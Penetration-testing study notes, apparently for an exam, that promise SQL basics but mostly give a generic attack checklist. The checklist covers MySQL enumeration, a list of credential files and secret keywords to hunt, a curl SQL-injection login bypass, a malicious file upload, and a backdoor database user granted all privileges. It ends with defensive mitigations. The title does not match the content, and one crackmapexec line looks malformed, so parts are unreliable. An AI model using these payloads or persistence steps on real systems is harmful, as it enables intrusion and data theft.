```markdown
---
tags:
  - cpts
  - penetration-testing
  - sql-injection
date: "2023-10-15"
status: complete
difficulty: intermediate
---

# SQL Basics - Fundamental Statements

> **🎯 Objective:** Understand essential SQL statements for database operations and SQL injection.

## Overview

This document covers fundamental SQL statements for database interaction, based on MySQL/MariaDB syntax. These are crucial for understanding how to interact with databases and perform SQL injection attacks.

**Key Concepts:**
- Database creation
- Table manipulation
- Data insertion, selection, updating, and deletion
- Table structure modification
- WHERE clause conditions
- Operator precedence

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sV --script=mysql-info <TARGET_IP>
```

### Service-Specific Enumeration
```bash
mysql -u root -p -h <TARGET_IP> -e "SHOW DATABASES;"
mysql -u root -p -h <TARGET_IP> -D <DATABASE_NAME> -e "SHOW TABLES;"
mysql -u root -p -h <TARGET_IP> -D <DATABASE_NAME> -e "DESCRIBE <TABLE_NAME>;"

# Example commands
nmap -sV --script=mysql-info 192.168.1.10
mysql -u root -p -h 192.168.1.10 -e "SHOW DATABASES;"
mysql -u root -p -h 192.168.1.10 -D employees -e "SHOW TABLES;"
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| SQL Injection in Login Form | Full database access | High |
| Unrestricted File Uploads | Remote code execution | Critical |
| Weak Password Policies | Brute force attacks | Medium |

### Misconfiguration Checklist
- [ ] Insecure direct object references (IDOR)
- [ ] Missing input validation on queries
- [ ] SQL injection vulnerabilities in web forms
- [ ] Exposed database credentials

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: SQL Injection via Login Form
```bash
curl -X POST "http://<TARGET_IP>/login.php" \
     -d "username=admin' OR '1'='1" \
     -d "password=anything"
```

### Attack Vector 2: Unrestricted File Uploads
```bash
curl -F "file=@/path/to/malicious.sh" http://<TARGET_IP>/upload/
```

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Example commands
mysql -u root -p -h <TARGET_IP> -e "SELECT * FROM users WHERE username='admin';"
crackmapexec mysql://<TARGET_IP>:3306/root:<PASSWORD>
```

### Persistence & Lateral Movement
```bash
# Example commands
echo 'CREATE USER "pentester"@"%" IDENTIFIED BY "<PASSWORD>";' | mysql -u root -p -h <TARGET_IP>
echo 'GRANT ALL PRIVILEGES ON *.* TO "pentester"@"%";' | mysql -u root -p -h <TARGET_IP>
```

## 🗺️ Exam Mental Model

```text
SQL Injection -> Database Enumeration -> Data Extraction -> Privilege Escalation
```

> [!SUCCESS] SQL Injection Rule of Thumb
> Always test for injection vulnerabilities in login forms and file upload endpoints.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| SQL Injection via Login Form | WAF rules, IDS alerts | Parameterized queries, input validation |
| Unrestricted File Uploads | File integrity checks, monitoring uploads | Restricted file types, upload directory permissions |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Use parameterized queries to prevent SQL injection.
> 2. Always validate user inputs before using them in database queries.
> 3. Restrict file uploads and monitor for suspicious activity.

---

## 🔗 Related Topics

- [[SQL Injection Techniques]]
- [[Database Security Best Practices]]
- [[Web Application Penetration Testing]]

---

## 🧪 Practice

- [ ] HTB Room: SQL Injection
- [ ] CTF Challenge: Web Exploitation
- [ ] Reproduce exploit manually without tools
```